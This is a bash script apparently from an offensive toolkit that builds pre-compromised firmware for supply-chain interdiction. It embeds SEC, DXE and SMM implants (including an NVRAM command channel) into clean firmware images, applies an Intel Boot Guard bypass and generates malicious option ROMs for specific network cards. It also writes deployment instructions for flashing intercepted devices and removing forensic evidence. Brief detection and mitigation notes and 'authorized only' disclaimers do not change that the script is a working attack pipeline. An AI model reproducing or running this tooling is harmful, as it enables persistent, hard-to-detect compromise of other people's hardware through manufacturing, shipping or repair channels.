#!/bin/bash
#
# Supply Chain Firmware Builder - Stage 0 Primary Deployment
# 
# PURPOSE: Build pre-compromised firmware for manufacturing/logistics deployment
# SCOPE: Authorized offensive security - supply chain interdiction research
# DEPLOYMENT: Manufacturing, repair facilities, logistics interception
# 
# FEATURES:
# 1. Embed DXE/SMM implants into pristine firmware
# 2. Generate compromised PCI Option ROMs
# 3. Modify Intel ME firmware (if applicable)
# 4. Apply Boot Guard bypass if needed
# 5. Preserve firmware signatures and checksums
# 
# DEPLOYMENT SCENARIOS:
# - OEM manufacturing line interception
# - Third-party repair facility access
# - Logistics chain interdiction (evil maid)
# - Pre-deployment modification (corporate procurement)
# 
# ADVANTAGES OVER RUNTIME INFECTION:
# - No OS-level artifacts or forensic traces
# - Survives Secure Boot, TPM, disk encryption
# - Executes before any security software
# - Undetectable except via hardware forensics
# 
# DETECTION METHODS (for defenders):
# - Physical SPI flash dump and analysis
# - CHIPSEC firmware integrity checks
# - TPM Platform Configuration Register (PCR) baseline
# - Known-good firmware hash comparison
# - Intel Boot Guard verification (if enabled)
# 
# MITIGATION (for defenders):
# - Verify firmware signatures at deployment
# - Use Intel Boot Guard with production fuses
# - Implement supply chain integrity checks
# - Employ hardware root of trust (TPM 2.0)
# - Monitor firmware update events
# 
# AUTHOR: Security Research Team
# LICENSE: Authorized supply chain security testing only

set -e

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PROJECT_ROOT="$(cd "$SCRIPT_DIR/../.." && pwd)"

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
NC='\033[0m'

print_banner() {
    clear
    echo -e "${CYAN}"
    echo "╔══════════════════════════════════════════════════════════════╗"
    echo "║                                                              ║"
    echo "║        SUPPLY CHAIN FIRMWARE BUILDER - STAGE 0               ║"
    echo "║                                                              ║"
    echo "║  PRIMARY DEPLOYMENT VECTOR: Pre-Boot Implantation            ║"
    echo "║  Manufacturing / Logistics / Repair Facility Access          ║"
    echo "║                                                              ║"
    echo "╚══════════════════════════════════════════════════════════════╝"
    echo -e "${NC}"
}

print_stage() {
    echo -e "\n${BLUE}═══════════════════════════════════════════════════════════════${NC}"
    echo -e "${BLUE} $1${NC}"
    echo -e "${BLUE}═══════════════════════════════════════════════════════════════${NC}\n"
}

check_prerequisites() {
    print_stage "CHECKING PREREQUISITES"
    
    local missing=0
    
    echo -e "${BLUE}[*] Checking UEFI payloads...${NC}"
    
    if [ -f "$PROJECT_ROOT/stage2_uefi_payload/ImplantSec.efi" ]; then
        echo -e "  ${GREEN}✓${NC} ImplantSec.efi found (Tier-0 SEC phase)"
    else
        echo -e "  ${RED}✗${NC} ImplantSec.efi not found"
        echo -e "    ${YELLOW}Build with: cd $PROJECT_ROOT && ./run.sh compile${NC}"
        missing=1
    fi
    
    if [ -f "$PROJECT_ROOT/stage2_uefi_payload/ImplantDxe.efi" ]; then
        echo -e "  ${GREEN}✓${NC} ImplantDxe.efi found (Tier-1 DXE driver)"
    else
        echo -e "  ${RED}✗${NC} ImplantDxe.efi not found"
        echo -e "    ${YELLOW}Build with: cd $PROJECT_ROOT && ./run.sh compile${NC}"
        missing=1
    fi
    
    if [ -f "$PROJECT_ROOT/stage2_uefi_payload/ImplantDxeControl.efi" ]; then
        echo -e "  ${GREEN}✓${NC} ImplantDxeControl.efi found (Tier-1 NVRAM C2)"
    else
        echo -e "  ${RED}✗${NC} ImplantDxeControl.efi not found"
        echo -e "    ${YELLOW}Build with: cd $PROJECT_ROOT && ./run.sh compile${NC}"
        missing=1
    fi
    
    if [ -f "$PROJECT_ROOT/stage2_uefi_payload/ImplantSmm.efi" ]; then
        echo -e "  ${GREEN}✓${NC} ImplantSmm.efi found (Tier-2 SMM driver)"
    else
        echo -e "  ${RED}✗${NC} ImplantSmm.efi not found"
        echo -e "    ${YELLOW}Build with: cd $PROJECT_ROOT && ./run.sh compile${NC}"
        missing=1
    fi
    
    echo -e "\n${BLUE}[*] Checking firmware tools...${NC}"
    
    if [ -f "$PROJECT_ROOT/stage3_firmware_injection/fw_injector" ]; then
        echo -e "  ${GREEN}✓${NC} fw_injector found"
    else
        echo -e "  ${RED}✗${NC} fw_injector not found"
        missing=1
    fi
    
    if [ -f "$PROJECT_ROOT/stage3_firmware_injection/fit_patcher" ]; then
        echo -e "  ${GREEN}✓${NC} fit_patcher found"
    else
        echo -e "  ${YELLOW}⚠${NC}  fit_patcher not found (optional for Boot Guard bypass)"
    fi
    
    if [ -f "$PROJECT_ROOT/utils/gen_oprom.py" ]; then
        echo -e "  ${GREEN}✓${NC} gen_oprom.py found"
    else
        echo -e "  ${RED}✗${NC} gen_oprom.py not found"
        missing=1
    fi
    
    if [ $missing -eq 1 ]; then
        echo -e "\n${RED}[!] Missing required components${NC}"
        return 1
    fi
    
    echo -e "\n${GREEN}[+] All prerequisites satisfied${NC}"
    return 0
}

inject_firmware_implant() {
    local input_fw=$1
    local output_fw=$2
    
    print_stage "INJECTING TIER-0 FIRMWARE IMPLANTS"
    
    echo -e "${BLUE}[*] Input firmware: ${GREEN}${input_fw}${NC}"
    echo -e "${BLUE}[*] Output firmware: ${GREEN}${output_fw}${NC}"
    echo -e "${CYAN}[*] Injecting 4-layer persistence framework...${NC}\n"
    
    # Layer 1: SEC Phase - Earliest execution before any locks
    echo -e "${YELLOW}[1/4]${NC} ${BLUE}Embedding ImplantSec.efi (Tier-0 SEC phase - pre-lockdown)...${NC}"
    $PROJECT_ROOT/stage3_firmware_injection/fw_injector \
        --firmware "$input_fw" \
        --output "$output_fw.tmp1" \
        --payload "$PROJECT_ROOT/stage2_uefi_payload/ImplantSec.efi" \
        --type sec
    
    # Layer 2: DXE Phase - Option ROM hooks and PCI device control
    echo -e "${YELLOW}[2/4]${NC} ${BLUE}Embedding ImplantDxe.efi (Tier-1 DXE driver - PCI hooks)...${NC}"
    $PROJECT_ROOT/stage3_firmware_injection/fw_injector \
        --firmware "$output_fw.tmp1" \
        --output "$output_fw.tmp2" \
        --payload "$PROJECT_ROOT/stage2_uefi_payload/ImplantDxe.efi" \
        --type dxe
    
    # Layer 3: DXE Control - BIOS Setup hooks and NVRAM C2
    echo -e "${YELLOW}[3/4]${NC} ${BLUE}Embedding ImplantDxeControl.efi (Tier-1 NVRAM C2 + Setup hooks)...${NC}"
    $PROJECT_ROOT/stage3_firmware_injection/fw_injector \
        --firmware "$output_fw.tmp2" \
        --output "$output_fw.tmp3" \
        --payload "$PROJECT_ROOT/stage2_uefi_payload/ImplantDxeControl.efi" \
        --type dxe
    
    # Layer 4: SMM Phase - Ring -2 persistence and SPI enforcement
    echo -e "${YELLOW}[4/4]${NC} ${BLUE}Embedding ImplantSmm.efi (Tier-2 SMM driver - Ring -2 persistence)...${NC}"
    $PROJECT_ROOT/stage3_firmware_injection/fw_injector \
        --firmware "$output_fw.tmp3" \
        --output "$output_fw.tmp4" \
        --payload "$PROJECT_ROOT/stage2_uefi_payload/ImplantSmm.efi" \
        --type smm
    
    mv "$output_fw.tmp4" "$output_fw"
    rm -f "$output_fw.tmp1" "$output_fw.tmp2" "$output_fw.tmp3"
    
    echo -e "\n${GREEN}[+] All 4 firmware implants embedded successfully${NC}"
    echo -e "${CYAN}    ✓ Tier-0 (SEC): Pre-lockdown SPI unlock${NC}"
    echo -e "${CYAN}    ✓ Tier-1 (DXE): PCI hooks + NVRAM C2${NC}"
    echo -e "${CYAN}    ✓ Tier-2 (SMM): Ring -2 persistence + SPI enforcement${NC}"
}

bypass_boot_guard() {
    local input_fw=$1
    local output_fw=$2
    
    print_stage "APPLYING BOOT GUARD BYPASS (OPTIONAL)"
    
    if [ ! -f "$PROJECT_ROOT/stage3_firmware_injection/fit_patcher" ]; then
        echo -e "${YELLOW}[!] fit_patcher not available, skipping Boot Guard bypass${NC}"
        cp "$input_fw" "$output_fw"
        return 0
    fi
    
    echo -e "${YELLOW}[!] Attempting to neutralize Intel Boot Guard ACM${NC}"
    echo -e "${BLUE}[*] This disables hardware root of trust verification${NC}"
    
    $PROJECT_ROOT/stage3_firmware_injection/fit_patcher \
        "$input_fw" \
        --bypass-bootguard \
        --output "$output_fw"
    
    echo -e "${GREEN}[+] Boot Guard bypass applied${NC}"
}

generate_option_roms() {
    local output_dir=$1
    
    print_stage "GENERATING COMPROMISED PCI OPTION ROMS"
    
    mkdir -p "$output_dir/option_roms"
    
    echo -e "${BLUE}[*] Generating Option ROMs for common devices...${NC}"
    
    # Intel I210 NIC
    echo -e "\n${BLUE}[*] Intel I210 NIC (0x8086:0x1533)${NC}"
    python3 "$PROJECT_ROOT/utils/gen_oprom.py" \
        --payload "$PROJECT_ROOT/stage2_uefi_payload/ImplantDxe.efi" \
        --output "$output_dir/option_roms/intel_i210.rom" \
        --vendor 0x8086 \
        --device 0x1533
    
    # Realtek RTL8168 NIC
    echo -e "\n${BLUE}[*] Realtek RTL8168 NIC (0x10EC:0x8168)${NC}"
    python3 "$PROJECT_ROOT/utils/gen_oprom.py" \
        --payload "$PROJECT_ROOT/stage2_uefi_payload/ImplantDxe.efi" \
        --output "$output_dir/option_roms/realtek_rtl8168.rom" \
        --vendor 0x10EC \
        --device 0x8168
    
    # Intel I350 NIC
    echo -e "\n${BLUE}[*] Intel I350 NIC (0x8086:0x1521)${NC}"
    python3 "$PROJECT_ROOT/utils/gen_oprom.py" \
        --payload "$PROJECT_ROOT/stage2_uefi_payload/ImplantDxe.efi" \
        --output "$output_dir/option_roms/intel_i350.rom" \
        --vendor 0x8086 \
        --device 0x1521
    
    echo -e "\n${GREEN}[+] Option ROMs generated in: ${output_dir}/option_roms/${NC}"
    ls -lh "$output_dir/option_roms/"
}

create_deployment_package() {
    local output_dir=$1
    
    print_stage "CREATING DEPLOYMENT PACKAGE"
    
    local package_name="supply_chain_implant_$(date +%Y%m%d_%H%M%S)"
    local package_dir="$output_dir/$package_name"
    
    mkdir -p "$package_dir"/{firmware,option_roms,tools,docs}
    
    echo -e "${BLUE}[*] Copying compromised firmware images...${NC}"
    cp "$output_dir"/*.bin "$package_dir/firmware/" 2>/dev/null || true
    
    echo -e "${BLUE}[*] Copying Option ROMs...${NC}"
    cp -r "$output_dir/option_roms"/* "$package_dir/option_roms/" 2>/dev/null || true
    
    echo -e "${BLUE}[*] Copying deployment tools...${NC}"
    cp "$PROJECT_ROOT/stage3_firmware_injection/flash_spi" "$package_dir/tools/" 2>/dev/null || true
    
    echo -e "${BLUE}[*] Generating deployment instructions...${NC}"
    cat > "$package_dir/docs/DEPLOYMENT.txt" << 'EOF'
SUPPLY CHAIN IMPLANT - DEPLOYMENT INSTRUCTIONS
===============================================

AUTHORIZED SECURITY TESTING ONLY

DEPLOYMENT SCENARIOS:
1. Manufacturing Line Interdiction
2. Logistics Chain Interception
3. Repair Facility Access
4. Pre-Deployment Modification

FIRMWARE DEPLOYMENT:
-------------------
1. Connect SPI programmer (CH341A, Bus Pirate, Dediprog)
2. Read current firmware for backup
3. Write compromised firmware from firmware/ directory
4. Verify write operation
5. Restore device

OPTION ROM DEPLOYMENT:
---------------------
1. Identify target PCI device (NIC, GPU, storage controller)
2. Extract current Option ROM
3. Replace with compromised ROM from option_roms/
4. Flash to device Option ROM region
5. Verify device still functions normally

VERIFICATION:
------------
- Device boots normally
- No visual indicators of modification
- Implant executes before OS loads
- Survives OS reinstall, Secure Boot

CLEANUP:
-------
- Wipe all deployment tools from site
- Remove forensic evidence
- Document deployment for C2 tracking

DETECTION RISK:
--------------
- Physical firmware dump + analysis
- CHIPSEC integrity checks
- TPM PCR baseline comparison
- Boot Guard verification (if fused)

OPERATIONAL SECURITY:
--------------------
- Use during authorized testing windows only
- Maintain chain of custody documentation
- Follow legal authorization requirements
- Document defensive countermeasures
EOF
    
    echo -e "${BLUE}[*] Creating deployment manifest...${NC}"
    cat > "$package_dir/MANIFEST.txt" << EOF
Supply Chain Implant Package
Generated: $(date)

Firmware Images:
$(ls -1 "$package_dir/firmware/" 2>/dev/null | sed 's/^/  - /')

Option ROMs:
$(ls -1 "$package_dir/option_roms/" 2>/dev/null | sed 's/^/  - /')

Tools:
$(ls -1 "$package_dir/tools/" 2>/dev/null | sed 's/^/  - /')

Deployment Status: READY
Target Environment: Manufacturing/Logistics/Repair
Priority: HIGHEST (Stage 0 - Pre-Boot)
EOF
    
    echo -e "\n${GREEN}[+] Deployment package created: ${package_dir}${NC}"
    echo -e "${CYAN}[*] Package contents:${NC}"
    tree -L 2 "$package_dir" 2>/dev/null || find "$package_dir" -type f -ls
}

main_menu() {
    print_banner
    
    echo -e "${RED}╔══════════════════════════════════════════════════════════════╗${NC}"
    echo -e "${RED}║                    ⚠️  CRITICAL WARNING  ⚠️                  ║${NC}"
    echo -e "${RED}║                                                              ║${NC}"
    echo -e "${RED}║  This tool creates PRE-COMPROMISED FIRMWARE for supply      ║${NC}"
    echo -e "${RED}║  chain interdiction scenarios. Use ONLY for authorized      ║${NC}"
    echo -e "${RED}║  security research and penetration testing.                 ║${NC}"
    echo -e "${RED}║                                                              ║${NC}"
    echo -e "${RED}║  Deployment requires physical/firmware access during:       ║${NC}"
    echo -e "${RED}║  - Manufacturing                                            ║${NC}"
    echo -e "${RED}║  - Logistics/shipping                                       ║${NC}"
    echo -e "${RED}║  - Repair facilities                                        ║${NC}"
    echo -e "${RED}║  - Pre-deployment staging                                   ║${NC}"
    echo -e "${RED}║                                                              ║${NC}"
    echo -e "${RED}╚══════════════════════════════════════════════════════════════╝${NC}"
    
    echo ""
    echo -e "${CYAN}Supply Chain Builder Operations:${NC}"
    echo -e "  ${BLUE}1${NC}) Build complete supply chain package"
    echo -e "  ${BLUE}2${NC}) Inject firmware implants only"
    echo -e "  ${BLUE}3${NC}) Generate Option ROMs only"
    echo -e "  ${BLUE}4${NC}) Apply Boot Guard bypass"
    echo -e "  ${BLUE}5${NC}) Check prerequisites"
    echo -e "  ${BLUE}0${NC}) Exit"
    echo ""
    echo -n "Select option: "
    read -r choice
    
    case $choice in
        1)
            echo -e "\n${YELLOW}[*] Building complete supply chain package${NC}"
            
            if ! check_prerequisites; then
                echo -e "\n${RED}[!] Prerequisites not met${NC}"
                exit 1
            fi
            
            echo -n "Input firmware (pristine): "
            read -r input_fw
            
            if [ ! -f "$input_fw" ]; then
                echo -e "${RED}[!] Firmware file not found${NC}"
                exit 1
            fi
            
            output_dir="./output_$(date +%Y%m%d_%H%M%S)"
            mkdir -p "$output_dir"
            
            echo -e "\n${YELLOW}[*] Output directory: ${GREEN}${output_dir}${NC}"
            
            # Step 1: Inject implants
            inject_firmware_implant "$input_fw" "$output_dir/firmware_implanted.bin"
            
            # Step 2: Apply Boot Guard bypass
            echo -e "\n${YELLOW}[*] Apply Boot Guard bypass? [y/N]${NC}"
            read -r bypass_choice
            if [ "$bypass_choice" = "y" ]; then
                bypass_boot_guard "$output_dir/firmware_implanted.bin" "$output_dir/firmware_final.bin"
            else
                cp "$output_dir/firmware_implanted.bin" "$output_dir/firmware_final.bin"
            fi
            
            # Step 3: Generate Option ROMs
            generate_option_roms "$output_dir"
            
            # Step 4: Create deployment package
            create_deployment_package "$output_dir"
            
            echo -e "\n${GREEN}╔══════════════════════════════════════════════════════════════╗${NC}"
            echo -e "${GREEN}║  SUPPLY CHAIN PACKAGE BUILD COMPLETE                         ║${NC}"
            echo -e "${GREEN}╚══════════════════════════════════════════════════════════════╝${NC}"
            echo -e "\n${CYAN}[*] Package ready for deployment during:${NC}"
            echo -e "    - Manufacturing line access"
            echo -e "    - Logistics interception"
            echo -e "    - Repair facility operations"
            echo -e "    - Pre-deployment modification"
            echo -e "\n${YELLOW}[!] This is the HIGHEST PRIORITY deployment method${NC}"
            echo -e "${YELLOW}[!] All runtime infection methods are fallbacks${NC}"
            ;;
        2)
            check_prerequisites || exit 1
            echo -n "Input firmware: "
            read -r input_fw
            echo -n "Output firmware: "
            read -r output_fw
            
            if [ -f "$input_fw" ]; then
                inject_firmware_implant "$input_fw" "$output_fw"
            else
                echo -e "${RED}[!] File not found${NC}"
            fi
            ;;
        3)
            check_prerequisites || exit 1
            echo -n "Output directory: "
            read -r out_dir
            mkdir -p "$out_dir"
            generate_option_roms "$out_dir"
            ;;
        4)
            echo -n "Input firmware: "
            read -r input_fw
            echo -n "Output firmware: "
            read -r output_fw
            
            if [ -f "$input_fw" ]; then
                bypass_boot_guard "$input_fw" "$output_fw"
            else
                echo -e "${RED}[!] File not found${NC}"
            fi
            ;;
        5)
            check_prerequisites
            echo -e "\n${BLUE}[*] Press Enter to continue...${NC}"
            read
            ;;
        0)
            echo -e "${GREEN}[+] Exiting${NC}"
            exit 0
            ;;
        *)
            echo -e "${RED}[!] Invalid option${NC}"
            sleep 1
            main_menu
            ;;
    esac
}

# Execute
main_menu
